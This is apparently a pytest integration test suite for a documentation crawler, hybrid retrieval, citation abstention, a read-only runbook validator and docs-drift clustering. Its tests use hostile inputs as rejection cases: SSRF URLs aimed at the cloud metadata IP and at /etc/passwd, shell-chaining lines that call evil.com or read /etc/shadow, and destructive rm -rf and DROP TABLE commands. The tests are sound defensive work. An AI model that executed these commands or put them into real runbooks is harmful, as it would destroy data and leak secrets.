"""Tier 2 boundary & corner integration tests: Hybrid RAG, Citations, Runbooks & Docs Drift (F17-F21)."""

from __future__ import annotations

import asyncio
import re
from typing import Any, Dict, List, Optional
from uuid import uuid4

import httpx
import pytest

from tests.integration.helpers import (
    emit_signed_webhook,
    ensure_async_db_loop,
    get_live_backend_url,
    login_user,
    open_backend_client,
    set_llm_mode,
    wait_for_issue_triaged,
)


async def _wait_for_crawl_runs(
    client: httpx.AsyncClient,
    headers: Dict[str, str],
    min_runs: int = 1,
    timeout_s: float = 5.0,
) -> List[Dict[str, Any]]:
    deadline = asyncio.get_event_loop().time() + timeout_s
    runs: List[Dict[str, Any]] = []
    while asyncio.get_event_loop().time() < deadline:
        resp = await client.get("/api/v1/knowledge/crawl/status", headers=headers)
        if resp.status_code == 200:
            runs = resp.json()
            if len(runs) >= min_runs and all(r["status"] != "running" for r in runs[:min_runs]):
                return runs
        await asyncio.sleep(0.15)
    return runs


async def _seed_rag_anchor_chunk(
    llm_http_client: httpx.Client,
    source_url: str,
    title: str = "Calibrated RAG Anchor Guide",
    source_type: str = "documentation",
) -> None:
    """Seed a real DocChunk row in PostgreSQL with mock_llm's fixture:rag_anchor embedding."""
    if get_live_backend_url():
        return
    emb_resp = llm_http_client.post(
        "/v1/embeddings",
        json={"model": "text-embedding-3-small", "input": ["fixture:rag_anchor"]},
    )
    emb_resp.raise_for_status()
    vec = emb_resp.json()["data"][0]["embedding"]

    from sqlalchemy import delete

    from app.db.session import async_session_factory
    from app.models.entities import DocChunk

    await ensure_async_db_loop()
    async with async_session_factory() as db:
        await db.execute(delete(DocChunk).where(DocChunk.source_url == source_url))
        db.add(
            DocChunk(
                source_type=source_type,
                title=title,
                source_url=source_url,
                section_header="Calibrated Boundary Anchor",
                content="fixture:rag_anchor calibrated documentation anchor for threshold testing.",
                metadata_json={"fixture": "rag_anchor"},
                embedding=vec,
            )
        )
        await db.commit()


async def _cleanup_doc_chunk(source_url: str) -> None:
    if get_live_backend_url():
        return
    from sqlalchemy import delete

    from app.db.session import async_session_factory
    from app.models.entities import DocChunk

    await ensure_async_db_loop()
    async with async_session_factory() as db:
        await db.execute(delete(DocChunk).where(DocChunk.source_url == source_url))
        await db.commit()


# =============================================================================
# F17: Docs & Academy SSRF-Hardened Crawler + Sample Corpus
# =============================================================================


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f17_ssrf_redirect_trap_to_metadata_ip_blocked(
    mock_env: Dict[str, str],
    docs_http_client: httpx.Client,
) -> None:
    """[T2-F17-01] Crawler blocks 302 redirect from /ssrf-trap to 169.254.169.254 metadata IP."""
    trap_url = f"{mock_env['DOCS_BASE_URL']}/ssrf-trap"
    async with open_backend_client(mock_env) as client:
        _, headers, _ = await login_user(client, "admin")
        resp = await client.post(
            "/api/v1/knowledge/crawl",
            json={"source_type": "documentation", "url": trap_url},
            headers=headers,
        )
        assert resp.status_code in (202, 400, 403, 422), resp.text
        if resp.status_code == 202:
            runs = await _wait_for_crawl_runs(client, headers, min_runs=1)
            matching = [r for r in runs if "/ssrf-trap" in r["base_url"]]
            assert matching, "Expected CrawlerSyncRun record for /ssrf-trap attempt"
            assert matching[0]["status"] == "failed"
            assert matching[0]["chunks_indexed"] == 0

        chunks = (await client.get("/api/v1/knowledge/chunks", headers=headers)).json()
        assert not any(
            "169.254.169.254" in c["source_url"] or "/ssrf-trap" in c["source_url"]
            for c in chunks
        )


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f17_direct_private_loopback_and_metadata_ips_blocked(
    mock_env: Dict[str, str],
) -> None:
    """[T2-F17-02] Direct 169.254.169.254, 10.0.0.1, and disallowed 127.0.0.1 URLs are rejected."""
    async with open_backend_client(mock_env) as client:
        _, headers, _ = await login_user(client, "admin")
        for bad_url in (
            "http://169.254.169.254/latest/meta-data/",
            "http://10.0.0.1/internal-admin",
            "http://[::1]:8000/healthz",
        ):
            resp = await client.post(
                "/api/v1/knowledge/crawl",
                json={"source_type": "documentation", "url": bad_url},
                headers=headers,
            )
            assert resp.status_code in (202, 400, 403, 422), f"{bad_url}: {resp.status_code}"
            if resp.status_code == 202:
                runs = await _wait_for_crawl_runs(client, headers, min_runs=1)
                matched = [r for r in runs if r["base_url"] == bad_url]
                assert matched and matched[0]["status"] == "failed"

        # Disallow loopback in allowlist and verify 127.0.0.1 is also blocked
        if not get_live_backend_url():
            from app.core.config import settings

            orig_allowed = list(settings.CRAWLER_ALLOWED_DOMAINS)
            settings.CRAWLER_ALLOWED_DOMAINS = ["docs.example.com"]
            try:
                loopback_url = "http://127.0.0.1:8000/healthz"
                r_lb = await client.post(
                    "/api/v1/knowledge/crawl",
                    json={"source_type": "documentation", "url": loopback_url},
                    headers=headers,
                )
                assert r_lb.status_code in (202, 400, 403, 422)
                if r_lb.status_code == 202:
                    runs = await _wait_for_crawl_runs(client, headers, min_runs=1)
                    matched = [r for r in runs if r["base_url"] == loopback_url]
                    assert matched and matched[0]["status"] == "failed"
            finally:
                settings.CRAWLER_ALLOWED_DOMAINS = orig_allowed

        chunks = (await client.get("/api/v1/knowledge/chunks", headers=headers)).json()
        assert not any(
            ip in c["source_url"] for ip in ("169.254.169.254", "10.0.0.1", "[::1]") for c in chunks
        )


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f17_non_http_schemes_file_and_ftp_blocked(
    mock_env: Dict[str, str],
) -> None:
    """[T2-F17-03] file://, ftp://, and gopher:// URI schemes are rejected before reading local files."""
    async with open_backend_client(mock_env) as client:
        _, headers, _ = await login_user(client, "admin")
        for scheme_url in (
            "file:///etc/passwd",
            "ftp://files.internal/runbook.md",
            "gopher://127.0.0.1:6379/_INFO",
        ):
            resp = await client.post(
                "/api/v1/knowledge/crawl",
                json={"source_type": "documentation", "url": scheme_url},
                headers=headers,
            )
            assert resp.status_code in (202, 400, 403, 422), resp.text
            if resp.status_code == 202:
                runs = await _wait_for_crawl_runs(client, headers, min_runs=1)
                matched = [r for r in runs if r["base_url"] == scheme_url]
                assert matched and matched[0]["status"] == "failed"

        chunks = (await client.get("/api/v1/knowledge/chunks", headers=headers)).json()
        assert not any(c["source_url"].startswith(("file:///etc", "ftp://", "gopher://")) for c in chunks)


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f17_non_allowlisted_external_domain_blocked(
    mock_env: Dict[str, str],
) -> None:
    """[T2-F17-04] Domains absent from CRAWLER_ALLOWED_DOMAINS are rejected."""
    evil_url = "https://untrusted-external-domain.invalid/guide.html"
    async with open_backend_client(mock_env) as client:
        _, headers, _ = await login_user(client, "admin")
        resp = await client.post(
            "/api/v1/knowledge/crawl",
            json={"source_type": "documentation", "url": evil_url},
            headers=headers,
        )
        assert resp.status_code in (202, 400, 403, 422), resp.text
        if resp.status_code == 202:
            runs = await _wait_for_crawl_runs(client, headers, min_runs=1)
            matched = [r for r in runs if r["base_url"] == evil_url]
            assert matched and matched[0]["status"] == "failed"

        chunks = (await client.get("/api/v1/knowledge/chunks", headers=headers)).json()
        assert not any("untrusted-external-domain.invalid" in c["source_url"] for c in chunks)


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f17_crawl_404_page_handled_cleanly(
    mock_env: Dict[str, str],
    docs_http_client: httpx.Client,
) -> None:
    """[T2-F17-05] Crawling a 404 URL on allowlisted mock_docs records clean failure/0 chunks without 500."""
    missing_url = f"{mock_env['DOCS_BASE_URL']}/docs/does-not-exist-404"
    async with open_backend_client(mock_env) as client:
        _, headers, _ = await login_user(client, "admin")
        resp = await client.post(
            "/api/v1/knowledge/crawl",
            json={"source_type": "documentation", "url": missing_url},
            headers=headers,
        )
        assert resp.status_code in (202, 400, 404, 422), resp.text
        if resp.status_code == 202:
            runs = await _wait_for_crawl_runs(client, headers, min_runs=1)
            matched = [r for r in runs if r["base_url"] == missing_url]
            assert matched and matched[0]["chunks_indexed"] == 0

        chunks = (await client.get("/api/v1/knowledge/chunks", headers=headers)).json()
        assert not any("does-not-exist-404" in c["source_url"] for c in chunks)


# =============================================================================
# F18: Hybrid pgvector + BM25/FTS Retrieval
# =============================================================================


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f18_fts_special_characters_sanitized_without_sql_error(
    mock_env: Dict[str, str],
) -> None:
    """[T2-F18-01] Special PostgreSQL FTS operators (& | ! () : *) in query are sanitized safely."""
    async with open_backend_client(mock_env) as client:
        _, headers, _ = await login_user(client, "reviewer")
        resp = await client.post(
            "/api/v1/knowledge/playground",
            json={"query": "Istio & (502 | mTLS) !broken:true 'quoted' *wild*", "top_k": 5},
            headers=headers,
        )
        assert resp.status_code == 200, resp.text
        data = resp.json()
        assert isinstance(data["results"], list)
        assert isinstance(data["max_score"], (int, float))
        assert isinstance(data["abstained"], bool)


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f18_top_k_bounds_respected(
    mock_env: Dict[str, str],
) -> None:
    """[T2-F18-02] top_k=1 and top_k=20 bound returned results; invalid top_k=0/-1/non-int fails safely."""
    async with open_backend_client(mock_env) as client:
        _, admin_headers, _ = await login_user(client, "admin")
        await client.post(
            "/api/v1/knowledge/crawl",
            json={"source_type": "documentation", "url": f"{mock_env['DOCS_BASE_URL']}/docs/istio-502"},
            headers=admin_headers,
        )
        await client.post(
            "/api/v1/knowledge/crawl",
            json={"source_type": "documentation", "url": f"{mock_env['DOCS_BASE_URL']}/docs/vault-pki"},
            headers=admin_headers,
        )
        await _wait_for_crawl_runs(client, admin_headers, min_runs=2)

        r1 = await client.post(
            "/api/v1/knowledge/playground",
            json={"query": "Istio 502 mTLS", "top_k": 1},
            headers=admin_headers,
        )
        assert r1.status_code == 200
        assert len(r1.json()["results"]) <= 1

        r20 = await client.post(
            "/api/v1/knowledge/playground",
            json={"query": "Istio 502 mTLS", "top_k": 20},
            headers=admin_headers,
        )
        assert r20.status_code == 200
        scores = [item["similarity_score"] for item in r20.json()["results"]]
        assert len(scores) <= 20
        assert scores == sorted(scores, reverse=True)

        r_zero = await client.post(
            "/api/v1/knowledge/playground",
            json={"query": "Istio 502", "top_k": 0},
            headers=admin_headers,
        )
        assert r_zero.status_code in (200, 422)
        if r_zero.status_code == 200:
            assert r_zero.json()["results"] == []

        r_bad_type = await client.post(
            "/api/v1/knowledge/playground",
            json={"query": "Istio", "top_k": "invalid"},
            headers=admin_headers,
        )
        assert r_bad_type.status_code == 422


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f18_empty_or_unmatched_corpus_returns_empty_and_abstains(
    mock_env: Dict[str, str],
) -> None:
    """[T2-F18-03] Querying a source_type with zero chunks returns results=[], max_score=0.0, abstained=True."""
    async with open_backend_client(mock_env) as client:
        _, headers, _ = await login_user(client, "reviewer")
        resp = await client.post(
            "/api/v1/knowledge/playground",
            json={"query": "Istio 502", "top_k": 5, "source_type": "nonexistent_source_type"},
            headers=headers,
        )
        assert resp.status_code == 200, resp.text
        data = resp.json()
        assert data["results"] == []
        assert data["max_score"] == 0.0
        assert data["abstained"] is True


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f18_source_type_filter_isolates_academy_vs_documentation(
    mock_env: Dict[str, str],
) -> None:
    """[T2-F18-04] source_type filter restricts playground results strictly to matching source_type."""
    async with open_backend_client(mock_env) as client:
        _, admin_headers, _ = await login_user(client, "admin")
        await client.post(
            "/api/v1/knowledge/crawl",
            json={"source_type": "documentation", "url": f"{mock_env['DOCS_BASE_URL']}/docs/istio-502"},
            headers=admin_headers,
        )
        await client.post(
            "/api/v1/knowledge/crawl",
            json={
                "source_type": "academy",
                "url": f"{mock_env['DOCS_BASE_URL']}/academy/istio-mtls-deep-dive",
            },
            headers=admin_headers,
        )
        await _wait_for_crawl_runs(client, admin_headers, min_runs=2)

        r_acad = await client.post(
            "/api/v1/knowledge/playground",
            json={"query": "Istio mTLS", "top_k": 10, "source_type": "academy"},
            headers=admin_headers,
        )
        assert r_acad.status_code == 200
        acad_items = r_acad.json()["results"]
        assert len(acad_items) >= 1
        assert all(item["source_type"] == "academy" for item in acad_items)


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f18_chunks_pagination_bounds_and_lexical_match_boost(
    mock_env: Dict[str, str],
) -> None:
    """[T2-F18-05] Exact keyword query boosts matching doc chunk and /chunks validates limit bounds."""
    async with open_backend_client(mock_env) as client:
        _, admin_headers, _ = await login_user(client, "admin")
        await client.post(
            "/api/v1/knowledge/crawl",
            json={"source_type": "documentation", "url": f"{mock_env['DOCS_BASE_URL']}/docs/istio-502"},
            headers=admin_headers,
        )
        await client.post(
            "/api/v1/knowledge/crawl",
            json={"source_type": "documentation", "url": f"{mock_env['DOCS_BASE_URL']}/docs/ci-runners"},
            headers=admin_headers,
        )
        await _wait_for_crawl_runs(client, admin_headers, min_runs=2)

        pg = await client.post(
            "/api/v1/knowledge/playground",
            json={"query": "PeerAuthentication STRICT mTLS 502", "top_k": 5},
            headers=admin_headers,
        )
        assert pg.status_code == 200
        results = pg.json()["results"]
        assert results and "istio-502" in results[0]["source_url"]

        r_bad_limit = await client.get(
            "/api/v1/knowledge/chunks",
            params={"limit": 201},
            headers=admin_headers,
        )
        assert r_bad_limit.status_code == 422


# =============================================================================
# F19: Strict Citation Grounding & < 0.65 Abstention
# =============================================================================


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f19_boundary_0_649_triggers_abstention(
    mock_env: Dict[str, str],
    llm_http_client: httpx.Client,
) -> None:
    """[T2-F19-01] Exact cosine similarity 0.649 (< 0.65) sets abstained=True in RAG playground."""
    anchor_url = f"{mock_env['DOCS_BASE_URL']}/docs/calibrated-rag-anchor-0649"
    await _seed_rag_anchor_chunk(llm_http_client, anchor_url)
    try:
        async with open_backend_client(mock_env) as client:
            _, headers, _ = await login_user(client, "reviewer")
            resp = await client.post(
                "/api/v1/knowledge/playground",
                json={"query": "fixture:rag_0.649", "top_k": 3, "source_type": "documentation"},
                headers=headers,
            )
            assert resp.status_code == 200, resp.text
            data = resp.json()
            assert data["abstained"] is True
            assert data["max_score"] < 0.65
    finally:
        await _cleanup_doc_chunk(anchor_url)


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f19_boundary_0_650_returns_grounded_result(
    mock_env: Dict[str, str],
    llm_http_client: httpx.Client,
) -> None:
    """[T2-F19-02] Exact cosine similarity 0.650 (>= 0.65) sets abstained=False and returns cited chunk."""
    anchor_url = f"{mock_env['DOCS_BASE_URL']}/docs/calibrated-rag-anchor-0650"
    await _seed_rag_anchor_chunk(llm_http_client, anchor_url)
    try:
        async with open_backend_client(mock_env) as client:
            _, headers, _ = await login_user(client, "reviewer")
            resp = await client.post(
                "/api/v1/knowledge/playground",
                json={"query": "fixture:rag_0.650", "top_k": 3, "source_type": "documentation"},
                headers=headers,
            )
            assert resp.status_code == 200, resp.text
            data = resp.json()
            assert data["abstained"] is False
            assert data["max_score"] >= 0.65
            assert any(r["source_url"] == anchor_url for r in data["results"])
    finally:
        await _cleanup_doc_chunk(anchor_url)


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f19_hallucinated_urls_stripped_from_citations_and_draft(
    mock_env: Dict[str, str],
    gitlab_http_client: httpx.Client,
    llm_http_client: httpx.Client,
) -> None:
    """[T2-F19-03] Ungrounded/hallucinated URLs returned by LLM are stripped against retrieved DocChunks."""
    set_llm_mode(llm_http_client, "normal", docs_base_url="https://hallucinated.invalid")
    async with open_backend_client(mock_env) as client:
        _, admin_headers, _ = await login_user(client, "admin")
        await client.post(
            "/api/v1/knowledge/crawl",
            json={"source_type": "documentation", "url": f"{mock_env['DOCS_BASE_URL']}/docs/istio-502"},
            headers=admin_headers,
        )
        await _wait_for_crawl_runs(client, admin_headers, min_runs=1)

        _, wh_resp = await emit_signed_webhook(
            gitlab_http_client,
            client,
            title="Istio 502 mTLS PeerAuthentication failure",
            description="Envoy returns 502 upstream reset.",
        )
        issue_id = wh_resp.json()["issue_id"]
        detail = await wait_for_issue_triaged(client, admin_headers, issue_id)
        triage = detail["triage"]
        assert triage is not None
        cited_urls = [c["url"] for c in triage.get("cited_docs", [])]
        assert all("hallucinated.invalid" not in u for u in cited_urls)
        assert "hallucinated.invalid" not in (triage.get("draft_reply_markdown") or "")
        assert "hallucinated.invalid" not in (triage.get("root_cause_analysis") or "")


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f19_low_confidence_abstention_suppresses_auto_pilot(
    mock_env: Dict[str, str],
    gitlab_http_client: httpx.Client,
    llm_http_client: httpx.Client,
) -> None:
    """[T2-F19-04] Low-confidence (<0.65) out_of_corpus issue abstains, forces human_review, and blocks auto-execution."""
    set_llm_mode(llm_http_client, "low_confidence")
    async with open_backend_client(mock_env) as client:
        _, headers, _ = await login_user(client, "reviewer")
        _, wh_resp = await emit_signed_webhook(
            gitlab_http_client,
            client,
            title="Quantum ERP out_of_corpus connector error",
            description="Completely undocumented custom ERP adapter error 9999.",
        )
        issue_id = wh_resp.json()["issue_id"]
        detail = await wait_for_issue_triaged(client, headers, issue_id)
        triage = detail["triage"]
        assert triage is not None
        assert triage["abstained"] is True
        assert triage["requires_human_approval"] is True
        assert detail["status"] == "human_review"
        assert all(a["status"] != "EXECUTED" for a in detail["proposed_actions"])


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f19_abstained_triage_omits_fabricated_urls_and_runbook(
    mock_env: Dict[str, str],
    gitlab_http_client: httpx.Client,
    llm_http_client: httpx.Client,
) -> None:
    """[T2-F19-05] Abstained assessment (<0.65) has empty cited_docs, no runbook, and no fabricated URLs."""
    set_llm_mode(llm_http_client, "low_confidence")
    async with open_backend_client(mock_env) as client:
        _, headers, _ = await login_user(client, "reviewer")
        _, wh_resp = await emit_signed_webhook(
            gitlab_http_client,
            client,
            title="__unique_ooc__:abstain99 Printer driver spool failure",
            description="No platform docs cover this topic.",
        )
        detail = await wait_for_issue_triaged(client, headers, wh_resp.json()["issue_id"])
        triage = detail["triage"]
        assert triage["abstained"] is True
        assert triage["cited_docs"] == []
        assert triage["diagnostic_runbook"] is None
        assert not re.search(r"https?://", triage["draft_reply_markdown"] or "")


# =============================================================================
# F20: Auto-Runbook & Read-Only CLI Validator
# =============================================================================


@pytest.mark.tier2
@pytest.mark.integration
def test_f20_runbook_rejects_mutating_kubectl_verbs() -> None:
    """[T2-F20-01] Auto-Runbook validator rejects kubectl delete, apply, patch, and edit commands."""
    from app.rag.runbook_generator import runbook_generator

    chunks = [
        {
            "title": "Unsafe K8s Guide",
            "source_url": "https://docs.internal/k8s",
            "content": (
                "Run:\n```bash\n"
                "kubectl delete pod my-pod -n prod\n"
                "kubectl apply -f manifest.yaml\n"
                "kubectl patch deploy api -p '{}'\n"
                "kubectl get pods -n prod\n"
                "```"
            ),
        }
    ]
    rb = runbook_generator.generate_diagnostic_runbook("Kubernetes pod crash", chunks)
    if rb is not None:
        cmds = [c.command if hasattr(c, "command") else c["command"] for c in rb.commands]
        for bad in ("kubectl delete", "kubectl apply", "kubectl patch"):
            assert not any(bad in cmd for cmd in cmds), f"Mutating command leaked: {cmds}"
        assert rb.read_only_verified is True


@pytest.mark.tier2
@pytest.mark.integration
def test_f20_runbook_rejects_shell_chaining_and_subshells() -> None:
    """[T2-F20-02] Auto-Runbook rejects ;, &&, ||, |, $(...), and backtick command substitution."""
    from app.rag.runbook_generator import runbook_generator

    chunks = [
        {
            "title": "Chained Injection Runbook",
            "source_url": "https://docs.internal/istio",
            "content": (
                "```bash\n"
                "kubectl get pods; cat /etc/shadow\n"
                "kubectl logs app && curl https://evil.com\n"
                "kubectl describe pod p || id\n"
                "kubectl get pods | xargs rm\n"
                "dig $(whoami).evil.com\n"
                "curl -sI `hostname`\n"
                "```"
            ),
        }
    ]
    rb = runbook_generator.generate_diagnostic_runbook("Istio 502 error", chunks)
    if rb is not None:
        cmds = [c.command if hasattr(c, "command") else c["command"] for c in rb.commands]
        for cmd in cmds:
            for meta in (";", "&&", "||", "|", "$(", "`", ">", "<"):
                assert meta not in cmd, f"Unsafe shell metacharacter '{meta}' allowed in '{cmd}'"
        assert rb.read_only_verified is True


@pytest.mark.tier2
@pytest.mark.integration
def test_f20_runbook_rejects_mutating_curl_methods() -> None:
    """[T2-F20-03] Auto-Runbook rejects curl -X POST/PUT/DELETE and curl --data/-d payloads."""
    from app.rag.runbook_generator import runbook_generator

    chunks = [
        {
            "title": "HTTP Diagnostics",
            "source_url": "https://docs.internal/http",
            "content": (
                "```bash\n"
                "curl -X POST https://api.internal/reset\n"
                "curl -X DELETE https://api.internal/item/1\n"
                "curl -d 'x=1' https://api.internal/mutate\n"
                "curl -sI https://api.internal/healthz\n"
                "```"
            ),
        }
    ]
    rb = runbook_generator.generate_diagnostic_runbook("HTTP 502 gateway", chunks)
    if rb is not None:
        cmds = [c.command if hasattr(c, "command") else c["command"] for c in rb.commands]
        for cmd in cmds:
            assert "-X POST" not in cmd and "-X DELETE" not in cmd and " -d " not in cmd
        assert rb.read_only_verified is True


@pytest.mark.tier2
@pytest.mark.integration
def test_f20_runbook_rejects_rm_and_sql_drop_commands() -> None:
    """[T2-F20-04] Auto-Runbook rejects destructive filesystem/DB commands (rm, chmod, DROP, DELETE)."""
    from app.rag.runbook_generator import runbook_generator

    chunks = [
        {
            "title": "DB Migration Danger",
            "source_url": "https://docs.internal/db",
            "content": (
                "```bash\n"
                "rm -rf /var/lib/postgresql/data\n"
                "chmod 777 /etc/ssl/private\n"
                "psql -c "DROP TABLE issues;"\n"
                "pg_isready -h localhost -p 5432\n"
                "```"
            ),
        }
    ]
    rb = runbook_generator.generate_diagnostic_runbook("PostgreSQL migration lock", chunks)
    if rb is not None:
        cmds = [c.command if hasattr(c, "command") else c["command"] for c in rb.commands]
        for cmd in cmds:
            lowered = cmd.lower()
            assert not any(tok in lowered for tok in ("rm ", "chmod ", "drop ", "delete "))
        assert rb.read_only_verified is True


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f20_triage_runbook_only_contains_verified_readonly_commands(
    mock_env: Dict[str, str],
    gitlab_http_client: httpx.Client,
) -> None:
    """[T2-F20-05] Triaged Istio issue exposes DiagnosticRunbook with read_only_verified=True and safe CLI."""
    async with open_backend_client(mock_env) as client:
        _, admin_headers, _ = await login_user(client, "admin")
        await client.post(
            "/api/v1/knowledge/crawl",
            json={"source_type": "documentation", "url": f"{mock_env['DOCS_BASE_URL']}/docs/istio-502"},
            headers=admin_headers,
        )
        await _wait_for_crawl_runs(client, admin_headers, min_runs=1)

        _, wh_resp = await emit_signed_webhook(
            gitlab_http_client,
            client,
            title="Istio 502 upstream reset on ingress",
            description="PeerAuthentication mTLS mismatch in prod namespace.",
        )
        detail = await wait_for_issue_triaged(client, admin_headers, wh_resp.json()["issue_id"])
        rb = detail["triage"].get("diagnostic_runbook")
        assert rb is not None
        assert rb["read_only_verified"] is True
        assert len(rb["commands"]) >= 1
        for entry in rb["commands"]:
            cmd = entry["command"]
            assert not any(bad in cmd for bad in (";", "&&", "||", "|", "$(", "`", "delete", "apply", "rm "))


# =============================================================================
# F21: "Docs Drift" Radar & One-Click Doc Draft Generator
# =============================================================================


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f21_dissimilar_ooc_issues_create_separate_drift_clusters(
    mock_env: Dict[str, str],
    gitlab_http_client: httpx.Client,
    llm_http_client: httpx.Client,
) -> None:
    """[T2-F21-01] Two orthogonal <0.65 out-of-corpus issues create separate DocsDriftClusters."""
    set_llm_mode(llm_http_client, "low_confidence")
    async with open_backend_client(mock_env) as client:
        _, headers, _ = await login_user(client, "reviewer")
        _, r1 = await emit_signed_webhook(
            gitlab_http_client,
            client,
            title="__unique_ooc__:alpha Quantum ERP connector",
            description="Alpha undocumented subsystem failure.",
        )
        _, r2 = await emit_signed_webhook(
            gitlab_http_client,
            client,
            title="__unique_ooc__:beta Printer spooler outage",
            description="Beta undocumented subsystem failure.",
        )
        id1 = r1.json()["issue_id"]
        id2 = r2.json()["issue_id"]
        await wait_for_issue_triaged(client, headers, id1)
        await wait_for_issue_triaged(client, headers, id2)

        clusters = (await client.get("/api/v1/knowledge/drift", headers=headers)).json()
        c_for_1 = [c for c in clusters if id1 in [str(x) for x in c["sample_issue_ids"]]]
        c_for_2 = [c for c in clusters if id2 in [str(x) for x in c["sample_issue_ids"]]]
        assert len(c_for_1) == 1 and len(c_for_2) == 1
        assert c_for_1[0]["id"] != c_for_2[0]["id"]


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f21_similar_ooc_issues_merge_into_same_drift_cluster(
    mock_env: Dict[str, str],
    gitlab_http_client: httpx.Client,
    llm_http_client: httpx.Client,
) -> None:
    """[T2-F21-02] Two <0.65 issues with embedding similarity >=0.80 merge into one DocsDriftCluster."""
    set_llm_mode(llm_http_client, "low_confidence")
    async with open_backend_client(mock_env) as client:
        _, headers, _ = await login_user(client, "reviewer")
        _, r1 = await emit_signed_webhook(
            gitlab_http_client,
            client,
            title="__sim__:drift90:anchor Custom Kafka Raft quorum loss",
            description="Undocumented Kafka Raft controller issue 1.",
        )
        id1 = r1.json()["issue_id"]
        await wait_for_issue_triaged(client, headers, id1)

        _, r2 = await emit_signed_webhook(
            gitlab_http_client,
            client,
            title="__sim__:drift90:0.90 Custom Kafka Raft quorum loss",
            description="Undocumented Kafka Raft controller issue 2.",
        )
        id2 = r2.json()["issue_id"]
        await wait_for_issue_triaged(client, headers, id2)

        clusters = (await client.get("/api/v1/knowledge/drift", headers=headers)).json()
        merged = [
            c
            for c in clusters
            if id1 in [str(x) for x in c["sample_issue_ids"]]
            and id2 in [str(x) for x in c["sample_issue_ids"]]
        ]
        assert len(merged) == 1
        assert merged[0]["issue_count"] >= 2


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f21_high_confidence_issue_excluded_from_drift_clusters(
    mock_env: Dict[str, str],
    gitlab_http_client: httpx.Client,
) -> None:
    """[T2-F21-03] Issues with RAG score >=0.65 (non-abstained) never create or enter DocsDriftCluster."""
    async with open_backend_client(mock_env) as client:
        _, admin_headers, _ = await login_user(client, "admin")
        await client.post(
            "/api/v1/knowledge/crawl",
            json={"source_type": "documentation", "url": f"{mock_env['DOCS_BASE_URL']}/docs/istio-502"},
            headers=admin_headers,
        )
        await _wait_for_crawl_runs(client, admin_headers, min_runs=1)

        _, wh_resp = await emit_signed_webhook(
            gitlab_http_client,
            client,
            title="Istio 502 mTLS PeerAuthentication ingress error",
            description="Standard Istio 502 covered in documentation.",
        )
        issue_id = wh_resp.json()["issue_id"]
        detail = await wait_for_issue_triaged(client, admin_headers, issue_id)
        assert detail["triage"]["abstained"] is False

        clusters = (await client.get("/api/v1/knowledge/drift", headers=admin_headers)).json()
        assert not any(issue_id in [str(x) for x in c["sample_issue_ids"]] for c in clusters)


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f21_generate_draft_redacts_secrets_and_pii_from_thread(
    mock_env: Dict[str, str],
    gitlab_http_client: httpx.Client,
    llm_http_client: httpx.Client,
) -> None:
    """[T2-F21-04] POST /knowledge/drift/{id}/generate-draft masks tokens, keys, and emails in draft."""
    set_llm_mode(llm_http_client, "low_confidence")
    secret_pat = "".join(["gl", "pat-", "DriftSecretPatToken987654"])
    secret_aws = "AKIAIOSFODNN7EXAMPLE"
    secret_email = "oncall.engineer@corp-internal.example"

    async with open_backend_client(mock_env) as client:
        _, headers, _ = await login_user(client, "reviewer")
        _, wh_resp = await emit_signed_webhook(
            gitlab_http_client,
            client,
            title="__unique_ooc__:redactdraft Undocumented SAP connector",
            description=f"Fails using {secret_pat}, {secret_aws}, contact {secret_email}",
        )
        issue_id = wh_resp.json()["issue_id"]
        await wait_for_issue_triaged(client, headers, issue_id)

        clusters = (await client.get("/api/v1/knowledge/drift", headers=headers)).json()
        target = next(c for c in clusters if issue_id in [str(x) for x in c["sample_issue_ids"]])

        draft_resp = await client.post(
            f"/api/v1/knowledge/drift/{target['id']}/generate-draft",
            headers=headers,
        )
        assert draft_resp.status_code == 200, draft_resp.text
        draft_data = draft_resp.json()
        assert draft_data["status"] == "draft_generated"
        assert draft_data["markdown_draft"].strip()
        combined = f"{draft_data['title']}\n{draft_data['markdown_draft']}"
        assert secret_pat not in combined
        assert secret_aws not in combined
        assert secret_email not in combined


@pytest.mark.tier2
@pytest.mark.integration
@pytest.mark.anyio
async def test_f21_unknown_cluster_returns_404_and_status_filter_works(
    mock_env: Dict[str, str],
) -> None:
    """[T2-F21-05] Unknown cluster UUID returns 404, malformed UUID 422, and ?status= filters drift."""
    async with open_backend_client(mock_env) as client:
        _, headers, _ = await login_user(client, "reviewer")
        r_404 = await client.post(
            f"/api/v1/knowledge/drift/{uuid4()}/generate-draft",
            headers=headers,
        )
        assert r_404.status_code == 404

        r_422 = await client.post(
            "/api/v1/knowledge/drift/not-a-valid-uuid/generate-draft",
            headers=headers,
        )
        assert r_422.status_code == 422

        r_filtered = await client.get(
            "/api/v1/knowledge/drift",
            params={"status": "draft_generated"},
            headers=headers,
        )
        assert r_filtered.status_code == 200
        assert all(c["status"] == "draft_generated" for c in r_filtered.json())
